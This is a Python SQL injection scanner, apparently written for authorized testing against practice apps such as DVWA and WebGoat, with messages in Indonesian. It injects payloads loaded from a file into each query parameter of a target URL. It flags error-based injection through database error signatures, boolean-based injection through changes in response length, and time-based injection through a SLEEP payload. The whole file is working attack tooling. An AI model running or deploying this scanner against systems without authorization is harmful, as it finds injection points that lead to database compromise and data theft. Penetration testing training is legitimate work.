#!/usr/bin/env python3
"""
SQL Injection Scanner — Educational / Authorized Testing Only.
Tested on: DVWA, OWASP Juice Shop, WebGoat
"""

import requests
import sys
import time
import argparse
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

# ANSI colors
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
RESET = "\033[0m"

# Common SQL error signatures
ERROR_SIGNATURES = [
    "sql syntax", "mysql_fetch", "mysqli", "you have an error in your sql",
    "warning: mysql", "unclosed quotation mark", "quoted string not properly terminated",
    "sqlite3.operationalerror", "ora-01756", "ora-00933", "postgresql",
    "psql:", "syntax error at or near", "microsoft ole db provider",
    "odbc sql server driver", "unclosed quotation",
]

# Time-based detection
TIME_DELAY = 5

HEADERS = {
    "User-Agent": "Mozilla/5.0 (SQLi-Scanner/1.0)"
}


def load_payloads(path="payloads.txt"):
    try:
        with open(path, "r") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"{RED}[!] payloads.txt tidak ditemukan{RESET}")
        sys.exit(1)


def build_url(base_url, param, payload):
    """Replace parameter value with payload."""
    parsed = urlparse(base_url)
    query = parse_qs(parsed.query)
    if param not in query:
        return None
    query[param] = [payload]
    new_query = urlencode(query, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


def check_error_based(response_text):
    lower = response_text.lower()
    for sig in ERROR_SIGNATURES:
        if sig in lower:
            return sig
    return None


def check_time_based(url, param, payload_tpl="' AND SLEEP({t}) -- "):
    """Send payload with time delay and measure response."""
    payload = payload_tpl.format(t=TIME_DELAY)
    test_url = build_url(url, param, payload)
    if not test_url:
        return False

    try:
        start = time.time()
        r = requests.get(test_url, headers=HEADERS, timeout=TIME_DELAY + 10)
        elapsed = time.time() - start
        return elapsed >= TIME_DELAY - 0.5
    except requests.RequestException:
        return False


def scan_url(url, payloads, timeout=10):
    """
    Scan every query param on a URL.
    Returns list of (param, payload, type) findings.
    """
    findings = []
    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    if not params:
        print(f"{YELLOW}[!] Tidak ada parameter query pada {url}{RESET}")
        return findings

    print(f"{BLUE}[*] Target: {url}{RESET}")
    print(f"{BLUE}[*] Parameters: {', '.join(params.keys())}{RESET}\n")

    for param in params:
        print(f"{YELLOW}[*] Testing parameter: {param}{RESET}")

        # Baseline
        try:
            baseline = requests.get(url, headers=HEADERS, timeout=timeout)
            baseline_len = len(baseline.text)
        except requests.RequestException as e:
            print(f"{RED}[!] Gagal request baseline: {e}{RESET}")
            continue

        for payload in payloads:
            test_url = build_url(url, param, payload)
            if not test_url:
                continue

            try:
                r = requests.get(test_url, headers=HEADERS, timeout=timeout)
            except requests.RequestException:
                continue

            # 1) Error-based
            error_sig = check_error_based(r.text)
            if error_sig:
                msg = f"[ERROR-BASED] param='{param}' payload='{payload}' sig='{error_sig}'"
                print(f"{GREEN}[+] {msg}{RESET}")
                findings.append((param, payload, "error-based", error_sig))
                continue

            # 2) Boolean-based (length change)
            if abs(len(r.text) - baseline_len) > 50:
                msg = f"[BOOLEAN] param='{param}' payload='{payload}' len={len(r.text)} vs {baseline_len}"
                print(f"{GREEN}[+] {msg}{RESET}")
                findings.append((param, payload, "boolean-based", len(r.text)))

        # 3) Time-based (only test once per param)
        print(f"{YELLOW}[*] Time-based check on '{param}'...{RESET}")
        if check_time_based(url, param):
            msg = f"[TIME-BASED] param='{param}' delay>={TIME_DELAY}s"
            print(f"{GREEN}[+] {msg}{RESET}")
            findings.append((param, "SLEEP", "time-based", TIME_DELAY))

    return findings


def main():
    parser = argparse.ArgumentParser(
        description="SQL Injection Scanner — Authorized Testing Only"
    )
    parser.add_argument("-u", "--url", required=True, help="URL target, misal: http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit")
    parser.add_argument("-p", "--payloads", default="payloads.txt", help="File payloads")
    parser.add_argument("-t", "--timeout", type=int, default=10)
    args = parser.parse_args()

    payloads = load_payloads(args.payloads)
    print(f"{BLUE}[*] Loaded {len(payloads)} payloads{RESET}\n")

    findings = scan_url(args.url, payloads, timeout=args.timeout)

    print("\n" + "=" * 60)
    if findings:
        print(f"{GREEN}[+] Total findings: {len(findings)}{RESET}")
        for f in findings:
            print(f"  -> {f}")
    else:
        print(f"{YELLOW}[-] No injection point found (may still exist).{RESET}")


if __name__ == "__main__":
    main()
